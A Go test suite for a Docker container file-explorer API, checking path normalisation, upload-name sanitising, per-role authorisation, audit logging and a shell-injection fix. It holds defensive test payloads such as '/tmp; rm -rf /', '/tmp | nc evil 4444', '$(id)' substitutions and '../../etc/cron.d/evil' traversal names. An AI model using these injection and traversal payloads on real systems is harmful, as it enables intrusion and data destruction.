package main

import (
	"archive/tar"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/labstack/echo/v4"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"lighthouse/db"
)

func TestNormalizeContainerPath(t *testing.T) {
	tests := []struct {
		in      string
		want    string
		wantErr bool
	}{
		{"", "/", false},
		{"/", "/", false},
		{"etc", "/etc", false},
		{"/etc/", "/etc", false},
		{"/etc/../../root", "/root", false},
		{"../../etc/passwd", "/etc/passwd", false},
		{"//a//b", "/a/b", false},
		{"/tmp; rm -rf /", "/tmp; rm -rf ", false},
		{"/a b/c", "/a b/c", false},
		{"/with\x00nul", "", true},
		{"/with\nnewline", "", true},
		{"/with\rreturn", "", true},
		{"/" + strings.Repeat("a", maxContainerPathLen), "", true},
	}
	for _, tc := range tests {
		got, err := normalizeContainerPath(tc.in)
		if tc.wantErr {
			assert.Error(t, err, "input %q", tc.in)
			continue
		}
		assert.NoError(t, err, "input %q", tc.in)
		assert.Equal(t, tc.want, got, "input %q", tc.in)
	}
}

func TestSanitizeUploadName(t *testing.T) {
	tests := []struct {
		in      string
		want    string
		wantErr bool
	}{
		{"report.txt", "report.txt", false},
		{"../../etc/cron.d/evil", "evil", false},
		{`..\..\windows\evil.exe`, "evil.exe", false},
		{"/abs/path/file.sh", "file.sh", false},
		{"", "", true},
		{"..", "", true},
		{".", "", true},
		{"/", "", true},
		{"a\x00b", "", true},
	}
	for _, tc := range tests {
		got, err := sanitizeUploadName(tc.in)
		if tc.wantErr {
			assert.Error(t, err, "input %q", tc.in)
			continue
		}
		assert.NoError(t, err, "input %q", tc.in)
		assert.Equal(t, tc.want, got, "input %q", tc.in)
	}
}

func TestParseLsOutput(t *testing.T) {
	gnu := `total 24
drwxr-xr-x 1 root root 4096 Nov 27 10:00 ./
drwxr-xr-x 1 root root 4096 Nov 27 10:00 ../
drwxr-xr-x 2 root root 4096 Nov 27 10:00 conf.d/
-rw-r--r-- 1 root root  612 Nov 27 10:00 nginx.conf
lrwxrwxrwx 1 root root   11 Nov 27 10:00 logs -> /var/log/nginx
-rw-r--r-- 1 root root    5 Nov 27 10:00 my file.txt
`
	entries := parseLsOutput("/etc/nginx", gnu)
	require.Len(t, entries, 4)
	assert.Equal(t, FileEntry{Name: "conf.d", Path: "/etc/nginx/conf.d", Size: 4096, Mode: "drwxr-xr-x", IsDir: true, ModTime: "Nov 27 10:00"}, entries[0])
	assert.Equal(t, "nginx.conf", entries[1].Name)
	assert.Equal(t, int64(612), entries[1].Size)
	assert.False(t, entries[1].IsDir)
	assert.Equal(t, "logs", entries[2].Name, "symlink target must not leak into the name")
	assert.Equal(t, "/etc/nginx/logs", entries[2].Path)
	assert.Equal(t, "my file.txt", entries[3].Name)

	busybox := `total 8
drwxr-xr-x    2 root     root          4096 Nov 27 10:00 bin
-rwxr-xr-x    1 root     root           117 Nov 27 10:00 entrypoint.sh
`
	entries = parseLsOutput("/", busybox)
	require.Len(t, entries, 2)
	assert.Equal(t, "/bin", entries[0].Path)
	assert.True(t, entries[0].IsDir)
	assert.Equal(t, "/entrypoint.sh", entries[1].Path)

	assert.Empty(t, parseLsOutput("/", ""))
	assert.NotNil(t, parseLsOutput("/", ""), "empty listings must serialise as [] not null")
}

func TestLimitedBuffer(t *testing.T) {
	lb := &limitedBuffer{limit: 5}
	n, err := lb.Write([]byte("abc"))
	assert.NoError(t, err)
	assert.Equal(t, 3, n)
	n, err = lb.Write([]byte("defgh"))
	assert.NoError(t, err)
	assert.Equal(t, 5, n, "Write must report the full length so the stream keeps draining")
	assert.Equal(t, "abcde", lb.buf.String())
	assert.True(t, lb.truncated)
	_, _ = lb.Write([]byte("zzz"))
	assert.Equal(t, "abcde", lb.buf.String())
}

// fileDocker is a mocked Docker daemon for the file explorer tests.
type fileDocker struct {
	mu         sync.Mutex
	running    bool
	name       string
	image      string
	archive    []byte // body served for GET /archive
	execCmds   [][]string
	putPath    string
	putTarName string
	putTarBody string
	getCalls   int
}

func (f *fileDocker) handler(t *testing.T) func(req *http.Request) (*http.Response, error) {
	return func(req *http.Request) (*http.Response, error) {
		f.mu.Lock()
		defer f.mu.Unlock()
		p := req.URL.Path
		switch {
		case strings.HasSuffix(p, "/json") && strings.Contains(p, "/containers/"):
			body, _ := json.Marshal(map[string]interface{}{
				"Id":     "abc123def4567890",
				"Name":   "/" + f.name,
				"State":  map[string]interface{}{"Running": f.running},
				"Config": map[string]interface{}{"Image": f.image},
			})
			return makeResponse(http.StatusOK, string(body)), nil
		case strings.HasSuffix(p, "/exec") && req.Method == http.MethodPost:
			var payload struct{ Cmd []string }
			_ = json.NewDecoder(req.Body).Decode(&payload)
			f.execCmds = append(f.execCmds, payload.Cmd)
			return makeResponse(http.StatusCreated, `{"Id":"exec-1"}`), nil
		case strings.HasSuffix(p, "/archive") && req.Method == http.MethodGet:
			f.getCalls++
			stat, _ := json.Marshal(map[string]interface{}{"name": "f", "size": 5, "mode": 420, "mtime": "2026-01-01T00:00:00Z"})
			resp := makeResponse(http.StatusOK, string(f.archive))
			resp.Header.Set("X-Docker-Container-Path-Stat", base64.StdEncoding.EncodeToString(stat))
			return resp, nil
		case strings.HasSuffix(p, "/archive") && req.Method == http.MethodPut:
			f.putPath = req.URL.Query().Get("path")
			tr := tar.NewReader(req.Body)
			if hdr, err := tr.Next(); err == nil {
				f.putTarName = hdr.Name
				b, _ := io.ReadAll(tr)
				f.putTarBody = string(b)
			}
			return makeResponse(http.StatusOK, ``), nil
		}
		t.Logf("unexpected docker call: %s %s", req.Method, req.URL.String())
		return makeResponse(http.StatusNotFound, `{"message":"not mocked"}`), nil
	}
}

func makeTar(t *testing.T, name, content string) []byte {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	require.NoError(t, tw.WriteHeader(&tar.Header{Name: name, Mode: 0644, Size: int64(len(content))}))
	_, err := tw.Write([]byte(content))
	require.NoError(t, err)
	require.NoError(t, tw.Close())
	return buf.Bytes()
}

// setupFileExplorerTest prepares a fresh DB with one user per role and turns
// the global shell switch on; it restores the globals afterwards.
func setupFileExplorerTest(t *testing.T) *fileDocker {
	t.Helper()
	require.NoError(t, db.InitDB(":memory:"))

	prevAllow, prevExcluded := AllowShell, excludedContainerNames
	AllowShell = true
	excludedContainerNames = nil
	t.Cleanup(func() { AllowShell, excludedContainerNames = prevAllow, prevExcluded })
	patternGeneration.Add(1)

	team := db.Team{ID: 1, Name: "ops", CanShell: true, AllowedContainers: "^web$"}
	require.NoError(t, db.GormDB.Create(&team).Error)
	teamID := team.ID
	users := []db.User{
		{ID: 1, Username: "admin", Email: "admin@t", IsAdmin: true, IsActive: true, CanShell: true},
		{ID: 2, Username: "dev", Email: "dev@t", IsActive: true, CanShell: true, IsRestrictedAccess: true, AllowedContainers: "^web$"},
		{ID: 3, Username: "noshell", Email: "noshell@t", IsActive: true, IsRestrictedAccess: true, AllowedContainers: ".*"},
		{ID: 4, Username: "teamer", Email: "teamer@t", IsActive: true, IsRestrictedAccess: true, AllowedContainers: ".*", TeamID: &teamID},
		{ID: 5, Username: "gone", Email: "gone@t", IsActive: true, CanShell: true, IsRestrictedAccess: true, AllowedContainers: ".*"},
		{ID: 6, Username: "other", Email: "other@t", IsActive: true, CanShell: true, IsRestrictedAccess: true, AllowedContainers: "^db$"},
	}
	for i := range users {
		require.NoError(t, db.GormDB.Create(&users[i]).Error)
	}
	require.NoError(t, db.GormDB.Model(&db.User{}).Where("id = ?", 5).Update("is_active", false).Error)

	return &fileDocker{running: true, name: "web", image: "nginx:alpine", archive: makeTar(t, "hostname", "web-1\n")}
}

func fileRequestContext(method, target string, body io.Reader, contentType string, claims *UserClaims) (echo.Context, *httptest.ResponseRecorder) {
	e := echo.New()
	req := httptest.NewRequest(method, target, body)
	if contentType != "" {
		req.Header.Set(echo.HeaderContentType, contentType)
	}
	rec := httptest.NewRecorder()
	c := e.NewContext(req, rec)
	c.SetParamNames("id")
	c.SetParamValues("abc123def4567890")
	if claims != nil {
		mockClaimsContext(c, claims)
	}
	return c, rec
}

func auditCount(action, status string) int64 {
	var n int64
	db.GormDB.Model(&db.AuditLog{}).Where("action = ? AND status = ?", action, status).Count(&n)
	return n
}

func TestFileExplorer_ContentRead_AuthorizationMatrix(t *testing.T) {
	tests := []struct {
		name       string
		userID     int
		allowShell bool
		container  string
		image      string
		excluded   []string
		wantStatus int
		wantAudit  string // "Forbidden" or "Success" or ""
	}{
		{name: "admin reads", userID: 1, allowShell: true, container: "web", wantStatus: 200, wantAudit: "Success"},
		{name: "visible dev with shell reads", userID: 2, allowShell: true, container: "web", wantStatus: 200, wantAudit: "Success"},
		{name: "team-granted shell reads", userID: 4, allowShell: true, container: "web", wantStatus: 200, wantAudit: "Success"},
		{name: "global shell switch off blocks even admins", userID: 1, allowShell: false, container: "web", wantStatus: 403},
		{name: "account without shell permission", userID: 3, allowShell: true, container: "web", wantStatus: 403, wantAudit: "Forbidden"},
		{name: "deactivated account", userID: 5, allowShell: true, container: "web", wantStatus: 403, wantAudit: "Forbidden"},
		{name: "container outside visibility pattern", userID: 6, allowShell: true, container: "web", wantStatus: 403, wantAudit: "Forbidden"},
		{name: "unknown user id", userID: 99, allowShell: true, container: "web", wantStatus: 403, wantAudit: "Forbidden"},
		{name: "platform container hidden from non-admin", userID: 2, allowShell: true, container: "lighthouse", image: "lighthouse:latest", wantStatus: 404},
		{name: "excluded container hidden from non-admin", userID: 2, allowShell: true, container: "web", excluded: []string{"web"}, wantStatus: 404},
		{name: "excluded container visible to admin", userID: 1, allowShell: true, container: "web", excluded: []string{"web"}, wantStatus: 200, wantAudit: "Success"},
	}
	for _, tc := range tests {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			fd := setupFileExplorerTest(t)
			AllowShell = tc.allowShell
			excludedContainerNames = tc.excluded
			fd.name = tc.container
			if tc.image != "" {
				fd.image = tc.image
			}
			cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

			c, rec := fileRequestContext(http.MethodGet, "/files/content?path=/etc/hostname", nil, "",
				&UserClaims{ID: tc.userID, Username: "u", IsAdmin: true /* a stale/forged claim must not matter */})
			assert.NoError(t, handleGETContainerFileContent(cli)(c))
			assert.Equal(t, tc.wantStatus, rec.Code, rec.Body.String())

			if tc.wantStatus == 200 {
				assert.Contains(t, rec.Body.String(), "web-1")
				assert.Equal(t, int64(1), auditCount("FILE_READ", "Success"))
			} else {
				assert.Equal(t, 0, fd.getCalls, "no file may be fetched when access is denied")
			}
			if tc.wantAudit == "Forbidden" {
				assert.Equal(t, int64(1), auditCount("FILE_READ", "Forbidden"))
			}
		})
	}
}

func TestFileExplorer_RejectsUnauthenticatedAndBadIDs(t *testing.T) {
	fd := setupFileExplorerTest(t)
	cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

	c, rec := fileRequestContext(http.MethodGet, "/files?path=/", nil, "", nil)
	assert.NoError(t, handleGETContainerFiles(cli)(c))
	assert.Equal(t, http.StatusUnauthorized, rec.Code)

	c, rec = fileRequestContext(http.MethodGet, "/files?path=/", nil, "", &UserClaims{ID: 1, Username: "admin"})
	c.SetParamValues("bad id; rm -rf /")
	assert.NoError(t, handleGETContainerFiles(cli)(c))
	assert.Equal(t, http.StatusBadRequest, rec.Code)
	assert.Empty(t, fd.execCmds)
}

func TestFileExplorer_AllEndpointsDenyUnauthorizedAccounts(t *testing.T) {
	type endpoint struct {
		name    string
		method  string
		target  string
		body    func() (io.Reader, string)
		handler func(*fileDocker, *testing.T) echo.HandlerFunc
	}
	endpoints := []endpoint{
		{"list", http.MethodGet, "/files?path=/", nil, nil},
		{"content", http.MethodGet, "/files/content?path=/etc/hostname", nil, nil},
		{"download", http.MethodGet, "/files/download?path=/etc/hostname", nil, nil},
		{"write", http.MethodPut, "/files/content", func() (io.Reader, string) {
			return strings.NewReader(`{"path":"/etc/hostname","content":"x"}`), echo.MIMEApplicationJSON
		}, nil},
		{"upload", http.MethodPost, "/files/upload", func() (io.Reader, string) {
			var buf bytes.Buffer
			mw := multipart.NewWriter(&buf)
			fw, _ := mw.CreateFormFile("file", "a.txt")
			_, _ = fw.Write([]byte("a"))
			_ = mw.Close()
			return &buf, mw.FormDataContentType()
		}, nil},
	}

	for _, ep := range endpoints {
		for _, userID := range []int{3, 5, 6} { // no shell permission, deactivated, not visible
			ep, userID := ep, userID
			t.Run(ep.name+"/user"+string(rune('0'+userID)), func(t *testing.T) {
				fd := setupFileExplorerTest(t)
				cli := mockDockerClientWithRoundTripper(t, fd.handler(t))
				var body io.Reader
				ct := ""
				if ep.body != nil {
					body, ct = ep.body()
				}
				c, rec := fileRequestContext(ep.method, ep.target, body, ct, &UserClaims{ID: userID, Username: "u"})

				var h echo.HandlerFunc
				switch ep.name {
				case "list":
					h = handleGETContainerFiles(cli)
				case "content":
					h = handleGETContainerFileContent(cli)
				case "download":
					h = handleGETContainerFileDownload(cli)
				case "write":
					h = handlePUTContainerFileContent(cli)
				case "upload":
					h = handlePOSTContainerFileUpload(cli)
				}
				assert.NoError(t, h(c))
				assert.Equal(t, http.StatusForbidden, rec.Code, rec.Body.String())
				assert.Empty(t, fd.execCmds, "nothing may be executed in the container")
				assert.Equal(t, 0, fd.getCalls)
				assert.Empty(t, fd.putPath, "nothing may be written to the container")
			})
		}
	}
}

// S-01: the directory path used to be interpolated into `sh -c "ls ... <path>"`.
// It must now reach the container as a single argv element after "--".
func TestFileExplorer_List_PathIsNeverInterpretedByAShell(t *testing.T) {
	payloads := []string{
		"/tmp; touch /pwned #",
		"/tmp && id",
		"/tmp`id`",
		"/tmp$(id)",
		"/tmp | nc evil 4444",
		"--help",
		"-la /root",
	}
	for _, payload := range payloads {
		payload := payload
		t.Run(payload, func(t *testing.T) {
			fd := setupFileExplorerTest(t)
			cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

			c, rec := fileRequestContext(http.MethodGet, "/files?path="+echoQueryEscape(payload), nil, "", &UserClaims{ID: 1, Username: "admin"})
			assert.NoError(t, handleGETContainerFiles(cli)(c))
			// The mocked daemon cannot hijack the exec stream, so the handler
			// ends in a 500 after issuing the exec requests we want to inspect.
			assert.Equal(t, http.StatusInternalServerError, rec.Code, rec.Body.String())

			require.NotEmpty(t, fd.execCmds)
			want, err := normalizeContainerPath(payload)
			require.NoError(t, err)
			for _, cmd := range fd.execCmds {
				require.GreaterOrEqual(t, len(cmd), 4, "cmd: %v", cmd)
				assert.Equal(t, "ls", cmd[0])
				assert.NotContains(t, cmd, "sh")
				assert.NotContains(t, cmd, "-c")
				assert.Equal(t, "--", cmd[len(cmd)-2], "options must be terminated before the path")
				assert.Equal(t, want, cmd[len(cmd)-1], "the path must be a single, unmodified argv element")
				assert.True(t, strings.HasPrefix(cmd[len(cmd)-1], "/"), "paths are always absolute so they can never look like an option")
			}
		})
	}
}

func echoQueryEscape(s string) string {
	return strings.NewReplacer(" ", "%20", ";", "%3B", "&", "%26", "`", "%60", "$", "%24", "|", "%7C", "#", "%23").Replace(s)
}

func TestFileExplorer_List_StoppedContainerIsAConflict(t *testing.T) {
	fd := setupFileExplorerTest(t)
	fd.running = false
	cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

	c, rec := fileRequestContext(http.MethodGet, "/files?path=/", nil, "", &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handleGETContainerFiles(cli)(c))
	assert.Equal(t, http.StatusConflict, rec.Code)
	assert.Empty(t, fd.execCmds)
}

func TestFileExplorer_Write_NormalizesPathAndCapsSize(t *testing.T) {
	fd := setupFileExplorerTest(t)
	cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

	c, rec := fileRequestContext(http.MethodPut, "/files/content",
		strings.NewReader(`{"path":"../../etc/./passwd","content":"hello"}`), echo.MIMEApplicationJSON, &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handlePUTContainerFileContent(cli)(c))
	assert.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, "/etc", fd.putPath)
	assert.Equal(t, "passwd", fd.putTarName)
	assert.Equal(t, "hello", fd.putTarBody)
	assert.Equal(t, int64(1), auditCount("FILE_WRITE", "Success"))

	big := `{"path":"/etc/big","content":"` + strings.Repeat("a", maxFileEditBytes+1) + `"}`
	c, rec = fileRequestContext(http.MethodPut, "/files/content", strings.NewReader(big), echo.MIMEApplicationJSON, &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handlePUTContainerFileContent(cli)(c))
	assert.Equal(t, http.StatusRequestEntityTooLarge, rec.Code)

	c, rec = fileRequestContext(http.MethodPut, "/files/content", strings.NewReader(`{"path":"/","content":"x"}`), echo.MIMEApplicationJSON, &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handlePUTContainerFileContent(cli)(c))
	assert.Equal(t, http.StatusBadRequest, rec.Code, "the root directory is not a writable file")
}

func TestFileExplorer_Upload_CannotEscapeTheChosenDirectory(t *testing.T) {
	fd := setupFileExplorerTest(t)
	cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	require.NoError(t, mw.WriteField("dir", "/srv/../srv/uploads"))
	fw, err := mw.CreateFormFile("file", "../../etc/cron.d/evil")
	require.NoError(t, err)
	_, _ = fw.Write([]byte("payload"))
	require.NoError(t, mw.Close())

	c, rec := fileRequestContext(http.MethodPost, "/files/upload", &buf, mw.FormDataContentType(), &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handlePOSTContainerFileUpload(cli)(c))
	assert.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, "/srv/uploads", fd.putPath)
	assert.Equal(t, "evil", fd.putTarName, "the client-supplied path components must be dropped")
	assert.Equal(t, "payload", fd.putTarBody)
	assert.Equal(t, int64(1), auditCount("FILE_UPLOAD", "Success"))
}

func TestFileExplorer_Download_SetsSafeHeadersAndAudits(t *testing.T) {
	fd := setupFileExplorerTest(t)
	cli := mockDockerClientWithRoundTripper(t, fd.handler(t))

	c, rec := fileRequestContext(http.MethodGet, "/files/download?path=/etc/we%22ird.txt", nil, "", &UserClaims{ID: 1, Username: "admin"})
	assert.NoError(t, handleGETContainerFileDownload(cli)(c))
	assert.Equal(t, http.StatusOK, rec.Code)
	assert.Equal(t, "application/x-tar", rec.Header().Get(echo.HeaderContentType))
	disp := rec.Header().Get(echo.HeaderContentDisposition)
	assert.True(t, strings.HasPrefix(disp, "attachment;"), disp)
	assert.NotContains(t, disp, "\"we\"ird", "a quote in the file name must not break out of the header value")
	assert.Equal(t, int64(1), auditCount("FILE_DOWNLOAD", "Success"))
}
